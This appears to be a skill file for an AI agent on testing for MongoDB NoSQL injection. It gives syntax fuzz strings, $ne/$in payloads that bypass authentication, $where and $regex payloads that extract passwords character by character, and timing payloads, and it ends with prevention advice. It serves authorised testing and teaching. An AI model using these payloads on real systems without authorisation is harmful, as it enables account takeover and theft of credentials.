---
name: nosql-injection
description: "Find and exploit NoSQL injection, especially MongoDB syntax and operator injection: auth bypass, $ne/$in/$regex/$where, data and field-name extraction, timing, and prevention. Use when testing NoSQL-backed APIs or labs."
---

# NoSQL injection

NoSQL injection has two main forms:

1. **Syntax injection** — break the query language syntax (similar to SQLi)
2. **Operator injection** — inject NoSQL query operators (`$ne`, `$in`,
   `$regex`, `$where`) via JSON or parameter syntax

Related skills: `sql-injection`, `api-testing`, `graphql`.

## 1. Detect syntax injection (MongoDB)

Test each input with special characters and fuzz strings:

```text
'"`{
;$Foo}
$Foo \xYZ
```

Example URL-encoded payload in a category parameter:

```text
'%22%60%7b%0d%0a%3b%24Foo%7d%0d%0a%24Foo%20%5cxYZ%00
```

Observe response changes. A single `'` may cause a syntax error; sending `\'`
may repair it — if behavior differs, input is likely reaching the query.

Test conditional behavior:

```text
fizzy' && 0 && 'x
fizzy' && 1 && 'x
```

If false/true conditions behave differently, you can influence query logic.

Override conditions with always-true JavaScript/syntax:

```text
fizzy'||'1'=='1
fizzy'%00
```

- Mongo may ignore characters after a null byte, dropping trailing conditions
  like `this.released == 1`.
- Be careful with always-true conditions that may reach update/delete queries.

## 2. Detect operator injection

In JSON bodies, replace a string with an object:

```json
{"username":"wiener","password":"peter"}
```

Try:

```json
{"username":{"$ne":"invalid"},"password":"peter"}
{"username":{"$ne":"invalid"},"password":{"$ne":"invalid"}}
{"username":{"$in":["admin","administrator","superadmin"]},"password":{"$ne":""}}
```

URL/form style: `username[$ne]=invalid` or `username[$in][]=admin`.

If URL-encoded operators don't work:

- Change GET to POST
- Change `Content-Type` to `application/json`
- Add JSON body with nested operator objects
- Try `$regex`, `$gt`, `$lt`, `$exists`, `$where`

Operators of interest: `$ne`, `$in`, `$regex`, `$where`, `$gt`, `$lt`,
`$exists`.

## 3. Extract data

### Using `$where` JavaScript

If input is evaluated in `this.username == '...'`:

```text
admin' && this.password[0] == 'a' || 'a'=='b
admin' && this.password.match(/\d/) || 'a'=='b
```

Extract passwords character by character.

Field-name discovery with `$where`:

```json
{"$where":"Object.keys(this)[0].match('^.{0}a.*')"}
```

Compare `this.username!='` vs `this.password!='` vs `this.foo!='` to confirm
field existence, or brute-force/character-extract field names with `keys()`.

### Using `$regex`

```json
{"username":"admin","password":{"$regex":"^a.*"}}
{"username":"admin","password":{"$regex":"^a"}}
```

Observe differences to extract values char by char.

### Timing

```json
{"$where": "sleep(5000)"}
```

Or JS busy-wait when no `sleep` exists. Establish a baseline first.

## 4. Auth bypass and impact

- `$ne`/`$in`/`$gt` on username/password can log in as the first matching user,
  often an admin.
- `$where`/`$regex` extraction can leak credentials and private data.
- NoSQL injection can lead to data modification, DoS, and server-side JS
  execution in some configurations.

## 5. Prevention

- Validate and sanitize input with allowlists.
- Use parameterized queries or driver APIs that separate values from query
  syntax.
- Reject objects/operators where scalar values are expected; allowlist accepted
  keys (`$`-prefixed keys should never come from users).
- Never pass user input into `$where`/server-side JavaScript; disable
  server-side JS where possible.
- Apply least privilege to the database account.
